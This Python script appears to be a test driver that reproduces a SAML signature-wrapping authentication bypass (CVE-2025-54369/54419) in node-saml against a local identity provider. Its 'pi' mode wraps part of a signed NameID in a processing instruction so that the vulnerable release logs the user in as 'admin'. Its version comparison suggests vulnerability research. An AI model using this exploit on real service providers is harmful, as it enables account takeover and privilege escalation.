"""SP-initiated SAML browser for CVE-2025-54369 / CVE-2025-54419 (node-saml / passport-saml) through the MSC
Logger proxy. Local reconstructed IdP mints a Response signed over #Response for the honest subject 'fakeadmin'.

conforming: POST the signed Response unchanged -> the SP serves 'fakeadmin'.
attack (processing-instruction signature wrapping, securing.pl CVE-2025-54419): wrap the 'fake' prefix of the
  signed NameID in a PI, '<?x fake?>admin'. xml-crypto's exclusive-c14n folds the PI data into the text, so the
  Response digest over 'fakeadmin' still verifies; node-saml 5.0.1 then reads the identity from the re-serialized
  original DOM (xml2js drops the PI) and serves 'admin'. node-saml 5.1.0 reads from the signed references and
  serves 'fakeadmin'. The served account differs from the signed Subject only on the affected release.
Usage: driver.py --proxy URL --sp URL --login P --acs P --app P --transform none|pi
"""
import base64, html, re, sys, urllib.parse
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
PROXY = opt('--proxy'); SP = opt('--sp'); LOGIN = opt('--login', '/login')
ACS = opt('--acs', '/acs'); APP = opt('--app', '/app'); TF = opt('--transform', 'none')
s = requests.Session(); s.proxies = {'http': PROXY}; s.trust_env = False


def follow(url, data=None, hops=12):
    r = None
    for _ in range(hops):
        for c in s.cookies: c.secure = False
        r = s.request('POST' if data is not None else 'GET', url, data=data, allow_redirects=False, timeout=30)
        data = None
        print('  %s %s' % (r.status_code, urllib.parse.urlparse(url).path))
        loc = r.headers.get('Location')
        if not loc: return r, url
        url = urllib.parse.urljoin(url, loc)
    return r, url


def fields(body):
    return {m.group(1): html.unescape(m.group(2))
            for m in re.finditer(r'<input[^>]*name="([^"]+)"[^>]*value="([^"]*)"', body, re.I)}


def pi_attack(xml):
    # the signed NameID is 'fakeadmin'; wrap the 'fake' prefix in a processing instruction.
    return xml.replace('>fakeadmin<', '><?x fake?>admin<', 1)


r, url = follow(SP + LOGIN)                 # T: LoginInit -> AuthnRedirect (302 to IdP /sso)
# r is now the IdP auto-POST form
form = fields(r.text)
if not form.get('SAMLResponse'):
    print('outcome: NO_SAMLRESPONSE', r.status_code, r.text[:200]); sys.exit(2)
raw = base64.b64decode(form['SAMLResponse']).decode('utf-8', 'replace')
if TF == 'pi':
    raw = pi_attack(raw)
form['SAMLResponse'] = base64.b64encode(raw.encode()).decode()
r, url = follow(SP + ACS, form)             # T3: ACS
o = requests.Session(); o.proxies = {'http': PROXY}; o.trust_env = False
o.cookies.update(s.cookies)
for c in o.cookies: c.secure = False
app = o.get(SP + APP, timeout=30)           # T4: AppAccess
print('outcome:', app.status_code, APP, re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', app.text))[:160])
